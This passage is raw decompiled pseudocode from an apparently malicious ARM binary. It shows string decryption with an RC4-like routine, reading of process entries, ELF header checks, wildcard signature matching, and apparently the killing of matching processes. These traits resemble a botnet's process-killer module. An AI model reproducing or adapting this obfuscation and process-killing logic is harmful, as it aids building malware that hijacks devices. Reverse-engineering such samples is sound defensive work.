                      bVar3 = abStack_238[sVar1];
                      abStack_238[iVar6] = abStack_238[bVar10];
                      cVar12 = bVar3 + cVar12;
                      abStack_238[bVar10] = bVar2;
                      if (-1 < (int)uVar4) {
                        uVar16 = uVar4 >> 0x1f | uVar4 << 1;
                      }
                      uVar19 = uVar19 - 1;
                      uVar17 = abStack_238
                               [(uint)abStack_238[(byte)(cVar12 + bVar10)] +
                                (uint)abStack_238[sVar1] & 0xff] ^ uVar16;
                      uVar4 = uVar17 & 0xff;
                      *pbVar20 = *pbVar20 ^ (byte)(uVar4 >> 4) ^
                                 ((byte)(uVar17 << 3) | (byte)(uVar4 >> 5));
                      pbVar20 = pbVar20 + 1;
                      uVar4 = uVar16;
                    } while (uVar19 != 0);
                  }
                  pbVar21[0xee] = 0;
                }
                pbVar20 = local_638;
                FUN_00061c30(pbVar20,*(undefined4 *)(pbVar21 + 0xe8));
                iVar6 = FUN_000621e4();
                (pbVar20 + iVar6)[0] = 0x2f;
                (pbVar20 + iVar6)[1] = 0;
                iVar6 = FUN_000621e4(pbVar20);
                (pbVar20 + iVar6)[0] = 0x31;
                (pbVar20 + iVar6)[1] = 0;
                *puVar9 = 0;
                iVar6 = FUN_000639f8(pbVar20,auStack_838,0x1ff);
                if (iVar6 < 1) goto LAB_00047158;
              }
              pbVar20 = DAT_0008723c;
              auStack_838[iVar6] = 0;
              if (DAT_0008723c[0x126] != 0) {
                FUN_00039b20(abStack_438);
                pbVar21 = *(byte **)(pbVar20 + 0x120);
                uVar19 = (uint)*(ushort *)(pbVar20 + 0x124);
                FUN_00036ff0(abStack_238,abStack_438,0x100);
                if (uVar19 != 0) {
                  iVar6 = 0;
                  bVar10 = 0;
                  cVar12 = '\0';
                  uVar4 = 1;
                  do {
                    iVar6 = (iVar6 + 1) % 0x100;
                    bVar2 = abStack_238[iVar6];
                    bVar10 = bVar2 + bVar10;
                    sVar1 = (short)iVar6 + (ushort)bVar10;
                    sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                    bVar3 = abStack_238[sVar1];
                    abStack_238[iVar6] = abStack_238[bVar10];
                    cVar12 = bVar3 + cVar12;
                    abStack_238[bVar10] = bVar2;
                    uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                    if (-1 < (int)uVar4) {
                      uVar16 = uVar4 >> 0x1f | uVar4 << 1;
                    }
                    uVar19 = uVar19 - 1;
                    uVar4 = (abStack_238
                             [(uint)abStack_238[(byte)(cVar12 + bVar10)] + (uint)abStack_238[sVar1]
                              & 0xff] ^ uVar16) & 0xff;
                    *pbVar21 = *pbVar21 ^ (byte)(uVar4 >> 4) ^
                               ((byte)((abStack_238
                                        [(uint)abStack_238[(byte)(cVar12 + bVar10)] +
                                         (uint)abStack_238[sVar1] & 0xff] ^ uVar16) << 3) |
                               (byte)(uVar4 >> 5));
                    pbVar21 = pbVar21 + 1;
                    uVar4 = uVar16;
                  } while (uVar19 != 0);
                }
                pbVar20[0x126] = 0;
              }
              iVar6 = FUN_0006229c(auStack_838,*(undefined4 *)(pbVar20 + 0x120),5);
              if (iVar6 != 0) {
                local_3844 = local_3844 + 1;
              }
            }
          }
LAB_00047158:
          iVar6 = FUN_00062558(auStack_383c);
          uVar19 = local_183c;
          if (iVar6 != 0) {
            uVar4 = FUN_000621e4(iVar6 + 1);
            if (uVar4 <= uVar19) {
              uVar16 = 0;
              puVar13 = local_1838;
              do {
                uVar17 = 0;
                if (uVar4 != 0) {
                  while( true ) {
                    pbVar21 = (byte *)(uint)*(byte *)(iVar6 + 1 + uVar17);
                    if (pbVar21 != (byte *)0x3f) {
                      pbVar20 = (byte *)(uint)(byte)puVar13[uVar17];
                    }
                    if (pbVar21 != (byte *)0x3f && pbVar20 != pbVar21) break;
                    uVar17 = uVar17 + 1;
                    if (uVar4 == uVar17) goto LAB_000471f0;
                  }
                }
                if (uVar17 == uVar4) {
LAB_000471f0:
                  if (uVar16 + uVar4 != -1) goto LAB_0004720c;
                  break;
                }
                uVar16 = uVar16 + 1;
                puVar13 = puVar13 + 1;
              } while (uVar16 <= uVar19 - uVar4);
            }
            local_3844 = local_3844 + 1;
          }
LAB_0004720c:
          if (local_3844 < 3) {
            piVar11 = (int *)thunk_FUN_0005c234(8);
            *piVar11 = iVar5;
            piVar11[1] = (int)DAT_00087240;
            DAT_00087240 = piVar11;
          }
          else {
            FUN_00061198(pbVar18);
            FUN_0005e5dc();
          }
        }
      }
      goto LAB_00046638;
    }
    FUN_0005abe4(iVar14);
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00047248 @ 00047248
// ---------------------------------------------------------

/* WARNING: Restarted to delay deadcode elimination for space: stack */

bool FUN_00047248(undefined4 param_1,undefined4 *param_2)

{
  short sVar1;
  char cVar2;
  char cVar3;
  uint uVar4;
  undefined4 uVar5;
  int iVar6;
  ushort *puVar7;
  int *piVar8;
  undefined4 *puVar9;
  int iVar10;
  ushort *puVar11;
  int extraout_r1;
  byte bVar12;
  uint extraout_r2;
  int *piVar13;
  char cVar14;
  undefined1 *puVar15;
  int iVar16;
  int *piVar17;
  int iVar18;
  uint uVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  byte *pbVar23;
  uint uVar24;
  bool bVar25;
  undefined8 in_d16;
  undefined8 uVar26;
  undefined8 in_d18;
  undefined1 local_2128 [512];
  int local_1f28 [1792];
  undefined1 auStack_328 [512];
  undefined4 local_128 [4];
  ushort auStack_118 [6];
  undefined4 uStack_10c;
  undefined4 local_108 [3];
  ushort auStack_fc [6];
  ushort local_f0 [102];
  
  FUN_00046180();
  FUN_00061b28(local_1f28,0,0x200);
  FUN_00061b28(auStack_328,0,0x200);
  iVar6 = DAT_0008723c;
  if (*(char *)(DAT_0008723c + 0x86) != '\0') {
    FUN_00039b20(local_2128);
    uVar24 = (uint)*(ushort *)(iVar6 + 0x84);
    pbVar23 = *(byte **)(iVar6 + 0x80);
    FUN_00036ff0(local_128,local_2128,0x100);
    if (uVar24 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar4 = 1;
      do {
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar18 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar18);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        uVar20 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar20 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar24 = uVar24 - 1;
        uVar4 = *(byte *)((int)local_128 +
                         ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                          (uint)*(byte *)((int)local_128 + iVar18) & 0xff)) ^ uVar20;
        uVar22 = uVar4 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar22 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar22 >> 5));
        pbVar23 = pbVar23 + 1;
        uVar4 = uVar20;
      } while (uVar24 != 0);
    }
    *(undefined1 *)(iVar6 + 0x86) = 0;
  }
  uVar5 = FUN_00061fe4(local_1f28,*(undefined4 *)(iVar6 + 0x80));
  FUN_00061c30(uVar5,param_1);
  if (*(char *)(iVar6 + 0xce) != '\0') {
    FUN_00039b20(local_2128);
    uVar24 = (uint)*(ushort *)(iVar6 + 0xcc);
    pbVar23 = *(byte **)(iVar6 + 200);
    FUN_00036ff0(local_128,local_2128,0x100);
    if (uVar24 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar4 = 1;
      do {
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar18 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar18);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        uVar20 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar20 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar4 = uVar20;
        uVar24 = uVar24 - 1;
        uVar20 = *(byte *)((int)local_128 +
                          ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                           (uint)*(byte *)((int)local_128 + iVar18) & 0xff)) ^ uVar4;
        uVar22 = uVar20 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar22 >> 4) ^ ((byte)(uVar20 << 3) | (byte)(uVar22 >> 5));
        pbVar23 = pbVar23 + 1;
      } while (uVar24 != 0);
    }
    *(undefined1 *)(iVar6 + 0xce) = 0;
  }
  FUN_00061c30(local_1f28,*(undefined4 *)(iVar6 + 200));
  iVar6 = FUN_000621e4();
  *(undefined1 *)((int)local_1f28 + iVar6) = 0;
  iVar6 = FUN_0005b27c(local_1f28,0);
  if (iVar6 < 0) {
    return false;
  }
  iVar10 = FUN_000639c4(iVar6,auStack_328,0x1ff);
  FUN_00063784(iVar6);
  iVar6 = DAT_0008723c;
  if (iVar10 == 0) {
    return false;
  }
  auStack_328[iVar10] = 0;
  if (*(char *)(DAT_0008723c + 0xfe) != '\0') {
    FUN_00039b20(local_2128);
    uVar24 = (uint)*(ushort *)(iVar6 + 0xfc);
    pbVar23 = *(byte **)(iVar6 + 0xf8);
    FUN_00036ff0(local_128,local_2128,0x100);
    if (uVar24 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar4 = 1;
      do {
        uVar20 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar18 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar18);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        if (-1 < (int)uVar4) {
          uVar20 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar24 = uVar24 - 1;
        uVar4 = *(byte *)((int)local_128 +
                         ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                          (uint)*(byte *)((int)local_128 + iVar18) & 0xff)) ^ uVar20;
        uVar22 = uVar4 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar22 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar22 >> 5));
        uVar4 = uVar20;
        pbVar23 = pbVar23 + 1;
      } while (uVar24 != 0);
    }
    *(undefined1 *)(iVar6 + 0xfe) = 0;
  }
  iVar10 = FUN_000626fc(auStack_328,*(undefined4 *)(iVar6 + 0xf8));
  if (iVar10 == 0) {
    return false;
  }
  iVar18 = FUN_00062638(iVar10 + 5,&DAT_00014fc0);
  uVar5 = FUN_00061198(iVar10 + 5 + iVar18);
  *param_2 = uVar5;
  FUN_00061b28(auStack_328,0,0x200);
  FUN_00061b28(local_2128,0,0x200);
  if (*(char *)(iVar6 + 0x86) != '\0') {
    FUN_00039b20(local_1f28);
    uVar24 = (uint)*(ushort *)(iVar6 + 0x84);
    pbVar23 = *(byte **)(iVar6 + 0x80);
    FUN_00036ff0(local_128,local_1f28,0x100);
    if (uVar24 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar4 = 1;
      do {
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar18 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar18);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        uVar20 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar20 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar4 = uVar20;
        uVar24 = uVar24 - 1;
        uVar20 = *(byte *)((int)local_128 +
                          ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                           (uint)*(byte *)((int)local_128 + iVar18) & 0xff)) ^ uVar4;
        uVar22 = uVar20 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar22 >> 4) ^ ((byte)(uVar20 << 3) | (byte)(uVar22 >> 5));
        pbVar23 = pbVar23 + 1;
      } while (uVar24 != 0);
    }
    *(undefined1 *)(iVar6 + 0x86) = 0;
  }
  uVar5 = FUN_00061fe4(auStack_328,*(undefined4 *)(iVar6 + 0x80));
  FUN_00061c30(uVar5,param_1);
  if (*(char *)(iVar6 + 0xe6) != '\0') {
    FUN_00039b20(local_1f28);
    uVar24 = (uint)*(ushort *)(iVar6 + 0xe4);
    pbVar23 = *(byte **)(iVar6 + 0xe0);
    FUN_00036ff0(local_128,local_1f28,0x100);
    if (uVar24 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar4 = 1;
      do {
        uVar20 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar18 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar18);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        if (-1 < (int)uVar4) {
          uVar20 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar24 = uVar24 - 1;
        uVar4 = *(byte *)((int)local_128 +
                         ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                          (uint)*(byte *)((int)local_128 + iVar18) & 0xff)) ^ uVar20;
        uVar22 = uVar4 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar22 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar22 >> 5));
        uVar4 = uVar20;
        pbVar23 = pbVar23 + 1;
      } while (uVar24 != 0);
    }
    *(undefined1 *)(iVar6 + 0xe6) = 0;
  }
  FUN_00061c30(auStack_328,*(undefined4 *)(iVar6 + 0xe0));
  iVar6 = FUN_000621e4();
  auStack_328[iVar6] = 0;
  uVar24 = FUN_000639f8(auStack_328,local_2128,0x1ff);
  if ((int)uVar24 < 1) {
    return 0 < (int)uVar24;
  }
  local_2128[uVar24] = 0;
  FUN_00062304(param_2 + 3,local_2128);
  iVar6 = DAT_0008723c;
  if (*(char *)(DAT_0008723c + 0xf6) != '\0') {
    FUN_00039b20(local_1f28);
    uVar4 = (uint)*(ushort *)(iVar6 + 0xf4);
    pbVar23 = *(byte **)(iVar6 + 0xf0);
    FUN_00036ff0(local_128,local_1f28,0x100);
    if (uVar4 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar20 = 1;
      do {
        uVar22 = (uVar20 >> 0x1f | uVar20 << 1) ^ 0xd800a4;
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar18 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar18);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        if (-1 < (int)uVar20) {
          uVar22 = uVar20 >> 0x1f | uVar20 << 1;
        }
        uVar4 = uVar4 - 1;
        uVar20 = *(byte *)((int)local_128 +
                          ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                           (uint)*(byte *)((int)local_128 + iVar18) & 0xff)) ^ uVar22;
        uVar21 = uVar20 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar21 >> 4) ^ ((byte)(uVar20 << 3) | (byte)(uVar21 >> 5));
        pbVar23 = pbVar23 + 1;
        uVar20 = uVar22;
      } while (uVar4 != 0);
    }
    *(undefined1 *)(iVar6 + 0xf6) = 0;
  }
  iVar6 = FUN_000626fc(param_2 + 3,*(undefined4 *)(iVar6 + 0xf0));
  if (iVar6 != 0) {
    param_2[2] = param_2[2] | 2;
  }
  iVar6 = FUN_0005b27c(local_2128,0);
  if (-1 < iVar6) {
    iVar10 = FUN_000639c4(iVar6,local_128,0x40);
    if (0 < iVar10) {
                    /* WARNING: Ignoring partial resolution of indirect */
      uVar4 = 0x464c457f;
      VectorCopyLong(in_d16,1,1);
      uVar26 = VectorUnzip(in_d18,1);
      puVar7 = (ushort *)uVar26;
      bVar25 = puVar7 == (ushort *)0x464c457f;
      if (bVar25) {
        puVar7 = auStack_118;
        uVar4 = (uint)auStack_118[0];
      }
      if (bVar25 && uVar4 == 2) {
        cVar14 = (char)puVar7[-6];
        puVar11 = auStack_fc;
        iVar10 = 0x20;
        if (cVar14 == '\x02') {
          puVar11 = local_f0;
          iVar10 = 0x38;
        }
        uVar4 = (uint)*puVar11;
        if (0x80 < uVar4) {
LAB_00047dc0:
          FUN_00063784(iVar6);
LAB_00047dc8:
          param_2[2] = param_2[2] | 1;
          goto LAB_00047b14;
        }
        uVar5 = *(undefined4 *)(puVar7 + 10);
        puVar9 = &uStack_10c;
        if (cVar14 == '\x02') {
          puVar9 = local_108;
        }
        if (cVar14 != '\x02') {
          uVar5 = 0;
        }
        FUN_00063938(iVar6,puVar11,*puVar9,uVar5);
        if (-1 < extraout_r1) {
          piVar8 = local_1f28;
          iVar10 = FUN_000639c4(iVar6,piVar8,iVar10 * uVar4);
          if (0 < iVar10) {
            if (uVar4 == 0) goto LAB_00047dc0;
            uVar20 = 1;
            piVar17 = piVar8;
            do {
              piVar13 = piVar8;
              if (cVar14 == '\x02') {
                piVar13 = piVar17;
              }
              iVar10 = *piVar13;
              if (uVar4 <= uVar20) break;
              piVar17 = piVar17 + 0xe;
              piVar8 = piVar8 + 8;
              uVar20 = uVar20 + 1;
            } while (iVar10 != 3);
            FUN_00063784(iVar6);
            if (iVar10 == 3) goto LAB_00047b14;
            goto LAB_00047dc8;
          }
        }
      }
    }
    FUN_00063784(iVar6);
  }
LAB_00047b14:
  iVar6 = DAT_0008723c;
  if (*(char *)(DAT_0008723c + 0x106) != '\0') {
    FUN_00039b20(local_1f28);
    pbVar23 = *(byte **)(iVar6 + 0x100);
    uVar4 = (uint)*(ushort *)(iVar6 + 0x104);
    FUN_00036ff0(local_128,local_1f28,0x100);
    if (uVar4 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar20 = 1;
      do {
        uVar22 = (uVar20 >> 0x1f | uVar20 << 1) ^ 0xd800a4;
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar18 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar18);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        if (-1 < (int)uVar20) {
          uVar22 = uVar20 >> 0x1f | uVar20 << 1;
        }
        uVar4 = uVar4 - 1;
        uVar20 = *(byte *)((int)local_128 +
                          ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                           (uint)*(byte *)((int)local_128 + iVar18) & 0xff)) ^ uVar22;
        uVar21 = uVar20 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar21 >> 4) ^ ((byte)(uVar20 << 3) | (byte)(uVar21 >> 5));
        uVar20 = uVar22;
        pbVar23 = pbVar23 + 1;
      } while (uVar4 != 0);
    }
    *(undefined1 *)(iVar6 + 0x106) = 0;
  }
  piVar8 = (int *)FUN_0005211c(*(undefined4 *)(iVar6 + 0x100),&DAT_00014e9b);
  if (piVar8 == (int *)0x0) goto LAB_00047d4c;
  iVar6 = piVar8[1];
  iVar10 = *piVar8;
  if (iVar6 < 1) {
LAB_00047d34:
    if (iVar10 != 0) goto LAB_00047d3c;
  }
  else {
    iVar18 = 0;
    do {
      iVar16 = *(int *)(iVar10 + iVar18 * 4);
      uVar4 = FUN_000621e4(iVar16);
      if (uVar4 <= uVar24) {
        puVar15 = local_2128;
        uVar22 = 0;
        uVar20 = extraout_r2;
        do {
          uVar21 = 0;
          if (uVar4 != 0) {
            while( true ) {
              uVar19 = (uint)*(byte *)(iVar16 + uVar21);
              if (uVar19 != 0x3f) {
                uVar20 = (uint)(byte)puVar15[uVar21];
              }
              if (uVar19 != 0x3f && uVar20 != uVar19) break;
              uVar21 = uVar21 + 1;
              if (uVar4 == uVar21) goto LAB_00047c68;
            }
          }
          if (uVar21 == uVar4) {
LAB_00047c68:
            if (0 < (int)(uVar22 + uVar4)) {
              param_2[2] = param_2[2] | 4;
            }
            break;
          }
          uVar22 = uVar22 + 1;
          puVar15 = puVar15 + 1;
        } while (uVar22 <= uVar24 - uVar4);
      }
      iVar18 = iVar18 + 1;
    } while (iVar18 != iVar6);
    if (iVar6 < 1) goto LAB_00047d34;
    iVar18 = 0;
    do {
      if (*(int *)(iVar10 + iVar18 * 4) != 0) {
        thunk_FUN_0005b784();
        *(undefined4 *)(iVar10 + iVar18 * 4) = 0;
      }
      iVar18 = iVar18 + 1;
    } while (iVar18 < iVar6);
LAB_00047d3c:
    thunk_FUN_0005b784(iVar10);
  }
  thunk_FUN_0005b784(piVar8);
LAB_00047d4c:
  iVar6 = FUN_00062558(local_2128);
  if (iVar6 != 0) {
    *(undefined1 *)(iVar6 + 1) = 0;
    uVar5 = FUN_000621e4(local_2128);
    FUN_00062304(param_2 + 0x403,local_2128,uVar5);
  }
  return 0 < (int)uVar24;
}


// ---------------------------------------------------------
// Function: FUN_00047e84 @ 00047e84
// ---------------------------------------------------------

void FUN_00047e84(void)

{
  undefined4 uVar1;
  int iVar2;
  bool bVar3;
  undefined8 uVar4;
  
  DAT_00083bf0 = FUN_0005df3c();
  if (DAT_00083bf0 != 0) {
    return;
  }
  uVar1 = FUN_00039f00(0x13,0);
  iVar2 = FUN_000639f8(uVar1,&DAT_00086c20,0x200);
  if (iVar2 != 0) {
    FUN_00061b28(&DAT_00083c10,0,0x3010);
    FUN_00047248("1",&DAT_00083c10);
    FUN_00046444();
    iVar2 = FUN_00063928();
    while (iVar2 != 1) {
      uVar4 = FUN_00063720();
      iVar2 = (int)((ulonglong)uVar4 >> 0x20);
      bVar3 = DAT_00087298 < (uint)uVar4;
      if ((int)(DAT_0008729c - (iVar2 + (uint)bVar3)) < 0 !=
          (SBORROW4(DAT_0008729c,iVar2) != SBORROW4(DAT_0008729c - iVar2,(uint)bVar3))) {
        FUN_00046444();
      }
      FUN_00063a98(250000);
      iVar2 = FUN_00063928();
    }
  }
  FUN_0005b1f4(0);
  FUN_00060e90();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00047f44 @ 00047f44
// ---------------------------------------------------------

void FUN_00047f44(void)

{
  if (DAT_00083bf0 == -1) {
    return;
  }
  FUN_0005e5dc();
  DAT_00083bf0 = 0xffffffff;
  return;
}


// ---------------------------------------------------------
// Function: FUN_00047f6c @ 00047f6c
// ---------------------------------------------------------

void FUN_00047f6c(void)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  int iVar5;
  int iVar6;
  int *piVar7;
  int iVar8;
  byte bVar9;
  uint extraout_r2;
  char cVar10;
  undefined1 *puVar11;
  int iVar12;
  uint uVar13;
  int iVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  byte *pbVar18;
  uint uVar19;
  int iVar20;
  undefined8 uVar21;
  undefined1 auStack_3248 [8204];
  uint local_123c;
  undefined1 local_1238 [4096];
  byte abStack_238 [272];
  byte abStack_128 [260];
  
  iVar12 = (int)DAT_00087244;
  if (DAT_00087244 != (int *)0x0) {
    do {
      iVar12 = *(int *)(iVar12 + 4);
      thunk_FUN_0005b784();
    } while (iVar12 != 0);
  }
  DAT_00087244 = (int *)0x0;
  uVar21 = FUN_00063720();
  iVar12 = DAT_0008723c;
  DAT_000872a4 = (undefined4)((ulonglong)uVar21 >> 0x20);
  DAT_000872a0 = (undefined4)uVar21;
  if (*(char *)(DAT_0008723c + 0x86) != '\0') {
    FUN_00039b20(auStack_3248);
    uVar19 = (uint)*(ushort *)(iVar12 + 0x84);
    pbVar18 = *(byte **)(iVar12 + 0x80);
    FUN_00036ff0(abStack_238,auStack_3248,0x100);
    if (uVar19 != 0) {
      iVar8 = 0;
      bVar9 = 0;
      cVar10 = '\0';
      uVar4 = 1;
      do {
        uVar15 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        iVar8 = (iVar8 + 1) % 0x100;
        bVar2 = abStack_238[iVar8];
        bVar9 = bVar2 + bVar9;
        sVar1 = (short)iVar8 + (ushort)bVar9;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_238[sVar1];
        abStack_238[iVar8] = abStack_238[bVar9];
        cVar10 = bVar3 + cVar10;
        abStack_238[bVar9] = bVar2;
        if (-1 < (int)uVar4) {
          uVar15 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar19 = uVar19 - 1;
        uVar4 = abStack_238
                [(uint)abStack_238[(byte)(cVar10 + bVar9)] + (uint)abStack_238[sVar1] & 0xff] ^
                uVar15;
        uVar17 = uVar4 & 0xff;
        *pbVar18 = *pbVar18 ^ (byte)(uVar17 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar17 >> 5));
        uVar4 = uVar15;
        pbVar18 = pbVar18 + 1;
      } while (uVar19 != 0);
    }
    *(undefined1 *)(iVar12 + 0x86) = 0;
    uVar21 = CONCAT44(DAT_000872a4,DAT_000872a0);
  }
  DAT_000872a4 = (undefined4)((ulonglong)uVar21 >> 0x20);
  DAT_000872a0 = (undefined4)uVar21;
  iVar12 = FUN_0005ac38(*(undefined4 *)(iVar12 + 0x80));
  if (iVar12 == 0) {
    return;
  }
LAB_00048134:
  do {
    do {
      iVar8 = FUN_0005ac88(iVar12);
      if (iVar8 == 0) {
        FUN_0005abe4(iVar12);
        return;
      }
      pbVar18 = (byte *)(iVar8 + 0x13);
    } while (9 < *pbVar18 - 0x30);
    iVar8 = FUN_00061198(pbVar18);
    iVar5 = FUN_00063918();
  } while ((iVar8 == iVar5) || (iVar5 = FUN_00063928(), piVar7 = DAT_00087244, iVar8 == iVar5));
  for (; piVar7 != (int *)0x0; piVar7 = (int *)piVar7[1]) {
    if (*piVar7 == iVar8) goto LAB_00048134;
  }
  FUN_00061b28(auStack_3248,0,0x3010);
  FUN_00046180(pbVar18,auStack_3248);
  uVar19 = local_123c;
  iVar5 = DAT_0008723c;
  if (0 < (int)local_123c) {
    if (*(char *)(DAT_0008723c + 0x10e) != '\0') {
      FUN_00039b20(abStack_238);
      pbVar18 = *(byte **)(iVar5 + 0x108);
      uVar4 = (uint)*(ushort *)(iVar5 + 0x10c);
      FUN_00036ff0(abStack_128,abStack_238,0x100);
      if (uVar4 != 0) {
        iVar6 = 0;
        bVar9 = 0;
        cVar10 = '\0';
        uVar15 = 1;
        do {
          iVar6 = (iVar6 + 1) % 0x100;
          bVar2 = abStack_128[iVar6];
          bVar9 = bVar2 + bVar9;
          sVar1 = (short)iVar6 + (ushort)bVar9;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar3 = abStack_128[sVar1];
          abStack_128[iVar6] = abStack_128[bVar9];
          cVar10 = bVar3 + cVar10;
          abStack_128[bVar9] = bVar2;
          uVar17 = (uVar15 >> 0x1f | uVar15 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar15) {
            uVar17 = uVar15 >> 0x1f | uVar15 << 1;
          }
          uVar4 = uVar4 - 1;
          uVar15 = (abStack_128
                    [(uint)abStack_128[(byte)(cVar10 + bVar9)] + (uint)abStack_128[sVar1] & 0xff] ^
                   uVar17) & 0xff;
